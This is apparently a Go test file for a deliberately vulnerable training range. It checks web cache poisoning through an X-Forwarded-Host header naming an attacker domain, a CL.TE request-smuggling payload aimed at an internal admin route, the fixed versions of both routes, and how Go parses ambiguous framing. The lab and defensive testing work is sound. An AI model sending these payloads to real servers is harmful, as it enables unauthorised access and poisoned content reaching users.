package smugglerange_test

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"smugglerange"
)

func newTestServer() (*smugglerange.Store, *httptest.Server) {
	store := smugglerange.NewStore()
	srv := httptest.NewServer(store.Routes())
	return store, srv
}

func TestVulnerableCachePoisoning(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// Step 1: Attacker sends poisoning request with unkeyed X-Forwarded-Host
	req, _ := http.NewRequest("GET", srv.URL+"/v0/static/config.js", nil)
	req.Header.Set("X-Forwarded-Host", "evil-cdn.attacker.com")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	if resp.Header.Get("X-Cache") != "MISS" {
		t.Fatalf("expected first request to be X-Cache: MISS, got %q", resp.Header.Get("X-Cache"))
	}

	// Step 2: Unsuspecting victim visits the clean URL with no special headers
	req2, _ := http.NewRequest("GET", srv.URL+"/v0/static/config.js", nil)
	resp2, err := http.DefaultClient.Do(req2)
	if err != nil {
		t.Fatal(err)
	}
	defer resp2.Body.Close()

	if resp2.Header.Get("X-Cache") != "HIT" {
		t.Fatalf("expected subsequent request to be X-Cache: HIT, got %q", resp2.Header.Get("X-Cache"))
	}

	bodyBytes, _ := io.ReadAll(resp2.Body)
	bodyStr := string(bodyBytes)
	if !strings.Contains(bodyStr, "evil-cdn.attacker.com") {
		t.Fatalf("expected poisoned cache to serve attacker domain to victim, got: %s", bodyStr)
	}
	if !strings.Contains(bodyStr, smugglerange.FlagPoison) {
		t.Fatalf("expected poisoned response to contain flag %s", smugglerange.FlagPoison)
	}
	t.Logf("✓ Vulnerability confirmed: victim served poisoned cache entry with flag: %s", smugglerange.FlagPoison)
}

func TestFixedCachePoisoning(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	req, _ := http.NewRequest("GET", srv.URL+"/v1/static/config.js", nil)
	req.Header.Set("X-Forwarded-Host", "evil-cdn.attacker.com")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	if resp.Header.Get("Vary") != "X-Forwarded-Host" {
		t.Fatalf("expected Vary: X-Forwarded-Host header on fixed route, got %q", resp.Header.Get("Vary"))
	}

	bodyBytes, _ := io.ReadAll(resp.Body)
	if strings.Contains(string(bodyBytes), "evil-cdn.attacker.com") {
		t.Fatalf("fixed route should not reflect untrusted host in script body")
	}
	t.Log("✓ Fix verified: v1 rejected untrusted host and attached Vary: X-Forwarded-Host")
}

// buildCLTEAttack returns raw bytes for one front-end connection: request #1
// carries conflicting framing, and the victim's request follows it. The
// front-end trusts Content-Length, so the smuggled request is "inside" request
// #1 as far as it knows; Go's backend sees it as a request of its own.
func buildCLTEAttack() (stream string) {
	smuggled := "GET /v1/admin/users HTTP/1.1\r\nHost: internal-admin\r\n\r\n"
	body := "0\r\n\r\n" + smuggled
	req1 := fmt.Sprintf(
		"POST /v0/smuggle HTTP/1.1\r\nHost: edge\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n%s",
		len(body), body)
	victim := "GET /v0/intel HTTP/1.1\r\nHost: edge\r\n\r\n"
	return req1 + victim
}

func TestVulnerableCLTESmuggling(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	req, _ := http.NewRequest("POST", srv.URL+"/v0/smuggle", strings.NewReader(buildCLTEAttack()))
	req.Header.Set("Content-Type", "text/plain")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	bodyBytes, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK from the front-end simulation, got %d: %s", resp.StatusCode, bodyBytes)
	}

	var res map[string]any
	if err := json.Unmarshal(bodyBytes, &res); err != nil {
		t.Fatalf("failed to decode json: %v (%s)", err, bodyBytes)
	}

	if res["status"] != "desync_exploited" {
		t.Fatalf("expected desync_exploited, got %v: %s", res["status"], bodyBytes)
	}
	if res["flag"] != smugglerange.FlagSmuggle {
		t.Fatalf("expected flag %s, got %v", smugglerange.FlagSmuggle, res["flag"])
	}

	// The backend must have parsed a request the front-end never saw.
	smuggled, ok := res["smuggled_requests"].([]any)
	if !ok || len(smuggled) != 1 {
		t.Fatalf("expected exactly one smuggled request, got %v: %s", res["smuggled_requests"], bodyBytes)
	}
	s0 := smuggled[0].(map[string]any)
	if s0["target"] != "/v1/admin/users" {
		t.Fatalf("expected smuggled target /v1/admin/users, got %v", s0["target"])
	}

	frontEnd := res["front_end_saw"].([]any)
	backend := res["backend_saw"].([]any)
	if len(frontEnd) != 2 {
		t.Fatalf("expected the front-end to see 2 requests, got %d", len(frontEnd))
	}
	if len(backend) != 3 {
		t.Fatalf("expected the Go backend to parse 3 requests, got %d: %s", len(backend), bodyBytes)
	}
	t.Logf("✓ Desync confirmed: front-end saw %d requests, backend parsed %d, smuggled %v — flag: %s",
		len(frontEnd), len(backend), s0["target"], smugglerange.FlagSmuggle)
}

func TestFixedStrictEdgeRejectsAmbiguousFraming(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	// 1. The ambiguous CL+TE stream is refused by the strict edge with 400.
	req, _ := http.NewRequest("POST", srv.URL+"/v1/smuggle", strings.NewReader(buildCLTEAttack()))
	req.Header.Set("Content-Type", "text/plain")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	bodyBytes, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 from the strict edge, got %d: %s", resp.StatusCode, bodyBytes)
	}
	if !strings.Contains(string(bodyBytes), "ambiguous framing rejected") {
		t.Fatalf("expected ambiguity rejection, got: %s", bodyBytes)
	}
	// The honest note: this is the edge refusing, not Go rejecting.
	if !strings.Contains(string(bodyBytes), "does NOT reject") {
		t.Fatalf("expected the measured Go-origin note in the rejection, got: %s", bodyBytes)
	}

	// 2. A clean, unambiguous stream is forwarded and both parsers agree.
	clean := "POST /v1/smuggle HTTP/1.1\r\nHost: edge\r\nContent-Length: 5\r\n\r\nhello"
	req2, _ := http.NewRequest("POST", srv.URL+"/v1/smuggle", strings.NewReader(clean))
	req2.Header.Set("Content-Type", "text/plain")
	resp2, err := http.DefaultClient.Do(req2)
	if err != nil {
		t.Fatal(err)
	}
	defer resp2.Body.Close()

	var res2 map[string]any
	if err := json.NewDecoder(resp2.Body).Decode(&res2); err != nil {
		t.Fatalf("failed to decode json: %v", err)
	}
	if res2["status"] != "accepted_unambiguous" {
		t.Fatalf("expected accepted_unambiguous for a clean request, got %v", res2["status"])
	}
	t.Log("✓ Fix verified: strict edge refuses ambiguous framing and forwards clean requests")
}

// ── Measured ground truth: Go's own net/http parser ──────────
//
// The two-parser simulation above models the backend with http.ReadRequest.
// These tests prove against a live httptest.Server that the model matches the
// real server's behavior (the same behavior chapter 32 measured on Go 1.27).

func rawStatus(t *testing.T, raw string) string {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.Copy(io.Discard, r.Body)
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	conn, err := net.Dial("tcp", strings.TrimPrefix(srv.URL, "http://"))
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(3 * time.Second))

	if _, err := conn.Write([]byte(raw)); err != nil {
		t.Fatal(err)
	}
	status, err := bufio.NewReader(conn).ReadString('\n')
	if err != nil {
		t.Fatalf("failed to read status line: %v", err)
	}
	return strings.TrimSpace(status)
}

func TestGoOriginFramingBehaviorMeasured(t *testing.T) {
	host := "Host: raw.test\r\n"
	cases := []struct {
		name   string
		raw    string
		status string
	}{
		{
			"Content-Length + Transfer-Encoding",
			"POST / HTTP/1.1\r\n" + host + "Content-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX",
			"HTTP/1.1 200 OK",
		},
		{
			"duplicate conflicting Content-Length",
			"POST / HTTP/1.1\r\n" + host + "Content-Length: 6\r\nContent-Length: 5\r\n\r\nhello",
			"HTTP/1.1 400 Bad Request",
		},
		{
			"unknown Transfer-Encoding",
			"POST / HTTP/1.1\r\n" + host + "Transfer-Encoding: xchunked\r\nContent-Length: 6\r\n\r\n0\r\n\r\n",
			"HTTP/1.1 501 Not Implemented",
		},
		{
			"clean control request",
			"POST / HTTP/1.1\r\n" + host + "Content-Length: 5\r\n\r\nhello",
			"HTTP/1.1 200 OK",
		},
	}
	for _, tc := range cases {
		if got := rawStatus(t, tc.raw); got != tc.status {
			t.Errorf("%s: expected %q, got %q", tc.name, tc.status, got)
		} else {
			t.Logf("%s → %s", tc.name, got)
		}
	}
}

func TestGoOriginDropsContentLengthWhenTEChunked(t *testing.T) {
	type observation struct {
		te       []string
		cl       int64
		clHeader string
	}
	seen := make(chan observation, 1)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.Copy(io.Discard, r.Body)
		seen <- observation{te: r.TransferEncoding, cl: r.ContentLength, clHeader: r.Header.Get("Content-Length")}
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	conn, err := net.Dial("tcp", strings.TrimPrefix(srv.URL, "http://"))
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(3 * time.Second))
	fmt.Fprint(conn, "POST / HTTP/1.1\r\nHost: raw.test\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX")

	if _, err := bufio.NewReader(conn).ReadString('\n'); err != nil {
		t.Fatalf("failed to read status line: %v", err)
	}
	obs := <-seen

	if len(obs.te) != 1 || obs.te[0] != "chunked" {
		t.Fatalf("expected TransferEncoding [chunked], got %v", obs.te)
	}
	if obs.cl != -1 {
		t.Fatalf("expected ContentLength -1 (dropped), got %d", obs.cl)
	}
	if obs.clHeader != "" {
		t.Fatalf("expected the Content-Length header to be removed, got %q", obs.clHeader)
	}
	t.Logf("✓ Measured on the live Go server: TE=%v, ContentLength=%d, Content-Length header dropped — the simulator's backend model matches", obs.te, obs.cl)
}

func TestVerifyEndpoint(t *testing.T) {
	_, srv := newTestServer()
	defer srv.Close()

	resp, err := http.Get(srv.URL + "/verify?lab=poison&flag=" + smugglerange.FlagPoison)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	var res map[string]any
	json.NewDecoder(resp.Body).Decode(&res)
	if res["solved"] != true {
		t.Fatalf("expected poison flag to verify: %v", res)
	}

	resp, err = http.Get(srv.URL + "/verify?lab=smuggle&flag=" + smugglerange.FlagSmuggle)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	json.NewDecoder(resp.Body).Decode(&res)
	if res["solved"] != true {
		t.Fatalf("expected smuggle flag to verify: %v", res)
	}
	t.Log("✓ /verify confirmed both flags")
}
